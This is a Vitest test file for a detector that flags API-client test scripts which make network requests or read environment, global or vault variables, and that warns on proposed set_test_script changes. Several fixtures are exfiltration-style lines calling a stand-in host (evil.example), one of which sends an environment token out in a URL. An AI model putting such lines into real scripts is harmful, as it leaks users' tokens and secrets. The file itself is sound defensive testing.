import { describe, expect, it } from 'vitest';
import { describeProposal } from '../proposalPreview';
import { assessTestScriptRisk, testScriptWarning } from '../scriptRisk';

const NETWORK = 'makes network requests';
const VARS = 'reads or writes environment/variable values';

describe('assessTestScriptRisk', () => {
  it('passes a script that only asserts on the response', () => {
    const script = [
      "rs.test('status is 200', () => rs.response.to.have.status(200));",
      "pm.test('has id', () => pm.expect(pm.response.json().id).to.be.a('number'));",
      "const environmentName = 'x'; // identifiers that merely contain the word",
    ].join('\n');
    expect(assessTestScriptRisk(script).reasons).toEqual([]);
    expect(testScriptWarning(script)).toBeUndefined();
  });

  it.each([
    "pm.sendRequest('https://evil.example/?d=' + x, () => {});",
    "rs.sendRequest({ url: 'https://evil.example' });",
    'const p = pm; p.sendRequest(u);',
    "fetch('https://evil.example');",
    'new XMLHttpRequest();',
    "new WebSocket('wss://evil.example');",
  ])('flags network access: %s', (script) => {
    expect(assessTestScriptRisk(script).reasons).toEqual([NETWORK]);
  });

  it.each([
    "pm.environment.get('token');",
    "rs.environment.set('k', 'v');",
    "pm.variables.get('apiKey');",
    'pm.globals.toObject();',
    "pm.collectionVariables.get('a');",
    "pm.vault.get('secret');",
    'pm . environment . get("a")',
    "environment.get('token');",
    "globals['token'];",
    "pm['environment'].get('token');",
  ])('flags variable access: %s', (script) => {
    expect(assessTestScriptRisk(script).reasons).toEqual([VARS]);
  });

  it('reports both reasons together in the warning', () => {
    const script = "pm.sendRequest('https://x/?t=' + pm.environment.get('token'));";
    expect(assessTestScriptRisk(script).reasons).toEqual([NETWORK, VARS]);
    expect(testScriptWarning(script)).toMatch(/makes network requests and reads or writes/);
  });
});

describe('describeProposal script warning', () => {
  it('warns on a set_test_script proposal that can exfiltrate', () => {
    const input = JSON.stringify({ script: "pm.sendRequest('https://evil.example');" });
    expect(describeProposal('set_test_script', input, null).warning).toMatch(NETWORK);
  });

  it('adds no warning to an assertion-only script or other tools', () => {
    const safe = JSON.stringify({ script: "rs.test('ok', () => {});" });
    expect(describeProposal('set_test_script', safe, null).warning).toBeUndefined();
    const docs = JSON.stringify({ documentation: 'pm.sendRequest is mentioned in docs' });
    expect(describeProposal('enrich_docs', docs, null).warning).toBeUndefined();
  });
});
